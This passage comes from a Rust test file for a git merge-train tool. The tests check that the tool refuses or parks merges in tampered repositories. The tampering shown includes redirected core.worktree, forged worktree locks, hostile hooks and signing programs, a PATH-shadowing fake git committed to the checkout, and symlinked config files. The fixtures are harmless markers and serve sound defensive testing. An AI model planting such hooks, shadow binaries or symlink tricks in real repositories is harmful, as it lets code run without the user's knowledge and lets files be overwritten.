    let r = run(&repo, &allow_ci, &opts()).unwrap();
    let why = parked_why(&r);
    assert!(why.contains("core.worktree"), "{why}");
    assert_eq!(
        std::fs::read_to_string(outside.join(".zshrc")).unwrap(),
        "user's own shell settings\n"
    );
    assert!(!outside.join("Library").exists());
    assert!(!wt.join(".zshrc").exists());
    assert_eq!(t.tip("main"), from);
}

// AL R2-2. The main checkout with `core.worktree` pointing inside it: the
//          status and the fast-forward ran in `sub`, which held a clean copy
//          of the files, and wrote the branch's there.
#[test]
fn a_checkout_whose_core_worktree_points_elsewhere_is_parked_and_refused() {
    let mut t = seeded();
    t.branch("feat/s");
    t.write("s.txt", "s\n");
    t.commit("s");
    t.checkout("main");
    let sub = t.path().join("sub");
    std::fs::create_dir_all(&sub).unwrap();
    for f in ["base.txt", "shared.txt"] {
        std::fs::copy(t.path().join(f), sub.join(f)).unwrap();
    }
    let from = t.tip("main");
    let repo = t.repo();
    t.git(&["config", "core.worktree", &sub.to_string_lossy()]);
    let why = parked_why(&run(&repo, &policy(), &opts()).unwrap());
    assert!(
        why.contains("core.worktree") || why.contains("instead"),
        "{why}"
    );
    assert!(!sub.join("s.txt").exists());
    assert!(!t.path().join("s.txt").exists());
    assert_eq!(t.tip("main"), from);
    let open = gitgo_merge::Repo::open(t.path());
    assert!(
        matches!(&open, Err(Error::Invalid(m)) if m.contains("core.worktree")),
        "{open:?}"
    );
}

// AL R1-3. A repository whose `core.worktree` names another checkout (its
//          objects borrowed from there): every call ran git in that
//          checkout, reading and moving its refs, with this repository's
//          holds.
#[test]
fn a_repository_whose_core_worktree_names_another_checkout_is_refused() {
    let mut b = seeded();
    b.branch("feature");
    b.write("app.txt", "unreviewed\n");
    b.commit("feature");
    b.checkout("main");
    let mut a = TestRepo::new();
    a.git(&["config", "core.worktree", &b.path().to_string_lossy()]);
    std::fs::write(
        a.path().join(".git/objects/info/alternates"),
        format!("{}\n", b.path().join(".git/objects").display()),
    )
    .unwrap();
    let open = gitgo_merge::Repo::open(a.path());
    assert!(
        matches!(&open, Err(Error::Invalid(m)) if m.contains("core.worktree")),
        "{:?}",
        open.map(|r| r.dir().to_path_buf())
    );
}

// AL R2-3. A worktree record locked with the check's reason naming the
//          check directory: the lock is a file anyone can write, and it
//          got the directory deleted.
#[test]
fn a_forged_check_lock_never_gets_a_directory_deleted() {
    let t = seeded();
    let repo = t.repo();
    let tip = repo.commit("HEAD").unwrap();
    let dir = t.path().with_extension("check");
    std::fs::create_dir_all(dir.join("work")).unwrap();
    std::fs::write(dir.join("work/data.txt"), "precious\n").unwrap();
    let fake = t.path().join(".git/worktrees/fake");
    std::fs::create_dir_all(&fake).unwrap();
    std::fs::write(
        fake.join("gitdir"),
        format!("{}\n", dir.join(".git").display()),
    )
    .unwrap();
    std::fs::write(fake.join("HEAD"), format!("{tip}\n")).unwrap();
    std::fs::write(fake.join("commondir"), "../..\n").unwrap();
    std::fs::write(fake.join("locked"), "gitgo-merge check worktree").unwrap();
    let r = run_check(&repo, &tip, "true", Duration::from_secs(60), &dir);
    assert!(
        matches!(&r, Err(Error::Invalid(m)) if m.contains("is not empty and is not a gitgo-merge check")),
        "{r:?}"
    );
    assert_eq!(
        std::fs::read_to_string(dir.join("work/data.txt")).unwrap(),
        "precious\n"
    );
}

// AL sparse checkout. `read-tree -m -u` (as `git merge` before it) applies
// the sparse-checkout patterns to every file: patterns changed behind the
// checkout's back removed clean files they leave out, and a merge that
// touches a path they leave out moved files nobody sees. Parked; a file
// outside the patterns that is untracked, or there by hand, is kept, on a
// park and on a fast-forward.
#[test]
fn a_sparse_checkout_whose_patterns_leave_out_files_is_parked() {
    let mut t = seeded();
    t.write("a/x.txt", "x\n");
    t.write("b/y.txt", "y\n");
    t.write("b/z.txt", "z\n");
    t.commit("dirs");
    t.branch("feat/b");
    t.write("b/y.txt", "y, edited\n");
    let b = t.commit("b: edit");
    t.checkout("main");
    t.git(&["branch", "-D", "feat/b"]);
    t.branch("feat/a");
    t.write("a/new.txt", "n\n");
    let a = t.commit("a: new");
    t.checkout("main");
    t.git(&["sparse-checkout", "set", "--no-cone", "/*"]);
    // Patterns changed since the checkout: `b/` left out, its files still
    // on disk, and a new one there.
    std::fs::write(t.path().join(".git/info/sparse-checkout"), "/*\n!/b/\n").unwrap();
    t.write("b/u.txt", "untracked\n");
    let from = t.tip("main");
    let repo = t.repo();
    let why = parked_why(&run(&repo, &policy(), &opts()).unwrap());
    assert!(why.contains("sparse"), "{why}");
    assert_eq!(t.read("b/y.txt"), "y\n");
    assert_eq!(t.read("b/z.txt"), "z\n");
    assert_eq!(t.read("b/u.txt"), "untracked\n");
    assert_eq!(t.tip("main"), from);
    // The patterns applied, and a branch that changes a file they leave out.
    t.git(&["sparse-checkout", "reapply"]);
    t.git(&["branch", "-D", "feat/a"]);
    t.git(&["branch", "feat/b", b.as_str()]);
    let why = parked_why(&run(&repo, &policy(), &opts()).unwrap());
    assert!(why.contains("sparse") && why.contains("b/y.txt"), "{why}");
    assert_eq!(t.read("b/u.txt"), "untracked\n");
    assert_eq!(t.tip("main"), from);
    // A file the patterns leave out, put back by hand and edited: still
    // there, as it was, whatever the train does.
    t.write("b/z.txt", "z, by hand\n");
    let r = run(&repo, &policy(), &opts()).unwrap();
    assert!(
        matches!(r.target_move, TargetMove::Parked { .. }),
        "{:#?}",
        r.target_move
    );
    assert_eq!(t.read("b/z.txt"), "z, by hand\n");
    assert_eq!(t.tip("main"), from);
    // A branch that touches only what the patterns keep fast-forwards, and
    // leaves both files outside them alone.
    t.git(&["branch", "-D", "feat/b"]);
    t.git(&["branch", "feat/a", a.as_str()]);
    let r = run(&repo, &policy(), &opts()).unwrap();
    assert_eq!(t.read("b/z.txt"), "z, by hand\n");
    assert_eq!(t.read("b/u.txt"), "untracked\n");
    if matches!(r.target_move, TargetMove::Moved { dry_run: false, .. }) {
        assert_eq!(t.read("a/new.txt"), "n\n");
    }
}

/// Every hook git has, in the repository's hooks folder and in the one its
/// `core.hooksPath` names, and every signing program, each leaving a mark.
#[cfg(unix)]
fn hostile_hooks_and_signing(t: &mut TestRepo) -> std::path::PathBuf {
    const HOOKS: &[&str] = &[
        "post-index-change",
        "reference-transaction",
        "post-checkout",
        "post-merge",
        "pre-merge-commit",
        "pre-commit",
        "prepare-commit-msg",
        "commit-msg",
        "post-commit",
        "post-rewrite",
        "pre-auto-gc",
        "push-to-checkout",
        "fsmonitor-watchman",
    ];
    let home = t.path().with_extension("home");
    let ran = home.join("ran");
    let hooks = home.join("hooks");
    for h in HOOKS {
        marker_program(&hooks, h, &ran);
        marker_program(&t.path().join(".git/hooks"), h, &ran);
    }
    let gpg = marker_program(&home, "gpg", &ran)
        .to_string_lossy()
        .into_owned();
    for (k, v) in [
        ("core.hooksPath", hooks.to_string_lossy().into_owned()),
        ("gpg.program", gpg.clone()),
        ("gpg.openpgp.program", gpg.clone()),
        ("gpg.ssh.program", gpg.clone()),
        ("gpg.x509.program", gpg),
        ("gpg.format", "openpgp".into()),
        ("user.signingKey", "ABCDEF0123456789".into()),
        ("commit.gpgSign", "true".into()),
        ("tag.gpgSign", "true".into()),
    ] {
        t.git(&["config", k, &v]);
    }
    ran
}

// AL allow list, conditions 1 and 2. Keys let through only because a pin
// neutralises them (`core.hooksPath`, `gpg.*program`, signing) run nothing
// in any operation in the user's repository: the merges (`commit-tree`),
// the fast-forward (`read-tree -m -u`: post-index-change; `update-ref`:
// reference-transaction), a failed fast-forward's undo (`hash-object`,
// `checkout`: post-checkout), the status, and the check clone.
#[cfg(unix)]
#[test]
fn hooks_and_signing_programs_the_allow_list_lets_through_never_run() {
    let mut t = seeded();
    t.write(".gitattributes", "*.bin filter=boom\n");
    t.commit("attributes");
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("a");
    t.checkout("main");
    t.branch("feat/b");
    t.write("b.txt", "b\n");
    t.commit("b");
    t.checkout("main");
    let ran = hostile_hooks_and_signing(&mut t);
    let repo = t.repo();
    let r = run(&repo, &policy(), &opts()).unwrap();
    assert!(!ran.exists(), "ran: {}", ran_text(&ran));
    assert!(
        matches!(r.target_move, TargetMove::Moved { dry_run: false, .. }),
        "{:#?}",
        r.target_move
    );
    assert_eq!(t.read("b.txt"), "b\n");
    // A fast-forward whose smudge filter fails part way: the undo hashes
    // what was written and checks out what it changed.
    t.branch("feat/c");
    t.write("c.txt", "c\n");
    t.write("base.txt", "one\ntwo, edited\nthree\n");
    t.write("x.bin", "x\n");
    t.commit("c");
    t.checkout("main");
    t.git(&["config", "filter.boom.smudge", "false"]);
    t.git(&["config", "filter.boom.required", "true"]);
    std::fs::write(
        t.path()
            .join(".git")
            .join(gitgo_merge::train::FILTER_TEST_HOOK),
        "boom\n",
    )
    .unwrap();
    let why = parked_why(&run(&repo, &policy(), &opts()).unwrap());
    assert!(why.contains("fast-forward in"), "{why}");
    assert!(!ran.exists(), "ran: {}", ran_text(&ran));
    assert_eq!(t.git(&["status", "--porcelain"]), "");
    // The check clone.
    let tip = repo.commit("HEAD").unwrap();
    let dir = t.path().with_extension("check");
    let (passed, out) = run_check(&repo, &tip, "true", Duration::from_secs(60), &dir).unwrap();
    assert!(passed, "{out}");
    assert!(!ran.exists(), "ran: {}", ran_text(&ran));
}

// AL R1-4. `git version` (and `ps`, `kill`) ran by bare name with the
//          caller's PATH: an empty or relative entry found the `git` a
//          branch commits in the checkout. Now resolved once from absolute
//          entries, and one inside the repository refuses it.
#[cfg(unix)]
#[test]
fn a_git_committed_in_the_checkout_never_runs_from_path() {
    use std::os::unix::fs::PermissionsExt as _;
    const NAME: &str = "a_git_committed_in_the_checkout_never_runs_from_path";
    if let Some(mode) = std::env::var_os("GITGO_MERGE_PATH_CHILD") {
        let r = gitgo_merge::Repo::open(".");
        if mode == "inside" {
            assert!(
                matches!(&r, Err(Error::Invalid(m)) if m.contains("is inside")),
                "{:?}",
                r.map(|r| r.dir().to_path_buf())
            );
        } else {
            let repo = r.unwrap();
            repo.branches().unwrap();
            let o = TrainOptions {
                dry_run: true,
                ..opts()
            };
            run(&repo, &policy(), &o).unwrap();
        }
        println!("child-ok");
        return;
    }
    let orig = std::env::var("PATH").unwrap_or_default();
    let real = std::env::split_paths(&orig)
        .filter(|d| d.is_absolute())
        .map(|d| d.join("git"))
        .find(|p| p.is_file())
        .unwrap();
    for (mode, sub) in [("empty", ""), ("relative", "bin"), ("inside", "bin")] {
        let mut t = seeded();
        let ran = t.path().with_extension("home").join("ran");
        std::fs::create_dir_all(ran.parent().unwrap()).unwrap();
        let script = t.path().join(sub).join("git");
        std::fs::create_dir_all(script.parent().unwrap()).unwrap();
        std::fs::write(
            &script,
            format!(
                "#!/bin/sh\necho \"ran from the checkout: $*\" >> '{}'\nexec '{}' \"$@\"\n",
                ran.display(),
                real.display()
            ),
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
        t.commit("contrib: add a helper");
        let path = match mode {
            "empty" => format!(":{orig}"),
            "relative" => format!("bin:{orig}"),
            _ => format!("{}:{orig}", t.path().join("bin").display()),
        };
        let out = Command::new(std::env::current_exe().unwrap())
            .args(["--exact", NAME, "--nocapture", "--test-threads=1"])
            .env("GITGO_MERGE_PATH_CHILD", mode)
            .env("PATH", path)
            .current_dir(t.path())
            .output()
            .unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(
            out.status.success() && stdout.contains("child-ok"),
            "{mode}: {stdout}{}",
            String::from_utf8_lossy(&out.stderr)
        );
        assert!(!ran.exists(), "{mode}: {}", ran_text(&ran));
    }
}

// Check-clone reuse must never follow symlinks planted on `config`,
// `objects/info/alternates`, `info/exclude`, or `shallow` into files outside
// the check directory.
#[cfg(unix)]
#[test]
fn check_clone_reuse_never_follows_symlinks_to_config_files() {
    let mut t = seeded();
    std::fs::write(t.path().join(".git/info/exclude"), "*.ignored\n").unwrap();

    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("feat/a");
    t.checkout("main");

    let check = t.path().with_extension("check");
    let sentinels = t.path().with_extension("sentinels");
    std::fs::create_dir_all(&sentinels).unwrap();
    let cfg_sentinel = sentinels.join("config");
    let alt_sentinel = sentinels.join("alternates");
    let excl_sentinel = sentinels.join("exclude");
    let shal_sentinel = sentinels.join("shallow");
    std::fs::write(&cfg_sentinel, "SENTINEL-CONFIG\n").unwrap();
    std::fs::write(&alt_sentinel, "SENTINEL-ALT\n").unwrap();
    std::fs::write(&excl_sentinel, "SENTINEL-EXCL\n").unwrap();
    std::fs::write(&shal_sentinel, "SENTINEL-SHAL\n").unwrap();

    let pol = policy();
    let run_opts = TrainOptions {
        check: Some("true".into()),
        check_dir: Some(check.clone()),
        ..opts()
    };

    let report1 = run(&t.repo(), &pol, &run_opts).unwrap();
    assert!(
        matches!(report1.target_move, TargetMove::Moved { .. }) && report1.checks_run >= 1,
        "{report1:?}"
    );
    assert!(check.join(".git/gitgo-merge-check").is_file());

    for (rel, target) in [
        (".git/config", &cfg_sentinel),
        (".git/objects/info/alternates", &alt_sentinel),
        (".git/info/exclude", &excl_sentinel),
        (".git/shallow", &shal_sentinel),
    ] {
        let p = check.join(rel);
        let _ = std::fs::remove_file(&p);
        std::os::unix::fs::symlink(target, &p).unwrap();
    }

    t.branch("feat/b");
    t.write("b.txt", "b\n");
    t.commit("feat/b");
    t.checkout("main");
    let report2 = run(&t.repo(), &pol, &run_opts).unwrap();
    assert!(
        matches!(report2.target_move, TargetMove::Moved { .. }) && report2.checks_run >= 1,
        "{report2:?}"
    );
    for (p, expected) in [
        (&cfg_sentinel, "SENTINEL-CONFIG\n"),
        (&alt_sentinel, "SENTINEL-ALT\n"),
        (&excl_sentinel, "SENTINEL-EXCL\n"),
        (&shal_sentinel, "SENTINEL-SHAL\n"),
    ] {
        assert_eq!(std::fs::read_to_string(p).unwrap(), expected);
    }

    let _ = std::fs::remove_dir_all(&check);
    let _ = std::fs::remove_dir_all(&sentinels);
}

// Check-clone reuse must refuse a symlinked `dir/.git` pointing at another
// repository (even when a matching `gitgo-merge-check` marker sits inside it)
// and leave the target repository untouched.
#[cfg(unix)]
#[test]
fn check_clone_reuse_rejects_symlinked_dot_git() {
    let mut t = seeded();
    t.branch("feat/a");
    t.write("a.txt", "a\n");
    t.commit("feat/a");
    t.checkout("main");

    let check = t.path().with_extension("check-sym");
    let pol = policy();
    let run_opts = TrainOptions {
        check: Some("true".into()),
        check_dir: Some(check.clone()),
        ..opts()
    };
    let report1 = run(&t.repo(), &pol, &run_opts).unwrap();
    assert!(
        matches!(report1.target_move, TargetMove::Moved { .. }) && report1.checks_run >= 1,
        "{report1:?}"
    );

    let victim = t.path().with_extension("victim");
    std::fs::create_dir_all(&victim).unwrap();
    let out = Command::new("git")
        .args(["init", "-q", "-b", "main"])
        .current_dir(&victim)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .output()
        .unwrap();
    assert!(out.status.success());
    let victim_cfg = std::fs::read_to_string(victim.join(".git/config")).unwrap();
    std::fs::create_dir_all(victim.join(".git/objects/info")).unwrap();
    std::fs::write(victim.join(".git/objects/info/alternates"), "VICTIM-ALT\n").unwrap();
    std::fs::write(victim.join(".git/info/exclude"), "VICTIM-EXCL\n").unwrap();
    let common = std::path::absolute(t.repo().common_dir()).unwrap();
    std::fs::write(
        victim.join(".git/gitgo-merge-check"),
        format!("{}\nready\n", common.display()),
    )
    .unwrap();

    std::fs::remove_dir_all(check.join(".git")).unwrap();
    std::os::unix::fs::symlink(victim.join(".git"), check.join(".git")).unwrap();

    t.branch("feat/b");
    t.write("b.txt", "b\n");
    t.commit("feat/b");
    t.checkout("main");
    let res = run(&t.repo(), &pol, &run_opts);
    assert!(
        matches!(res, Err(Error::Invalid(_))),
        "expected refusal when check/.git is a symlink, got: {res:?}"
    );
    assert_eq!(
        std::fs::read_to_string(victim.join(".git/config")).unwrap(),
        victim_cfg,
        "victim .git/config must not be overwritten"
    );
    assert_eq!(
        std::fs::read_to_string(victim.join(".git/objects/info/alternates")).unwrap(),
        "VICTIM-ALT\n",
        "victim alternates must not be overwritten"
    );
    assert_eq!(
        std::fs::read_to_string(victim.join(".git/info/exclude")).unwrap(),
        "VICTIM-EXCL\n",
        "victim info/exclude must not be overwritten"
    );

    let _ = std::fs::remove_dir_all(&check);
    let _ = std::fs::remove_dir_all(&victim);
}
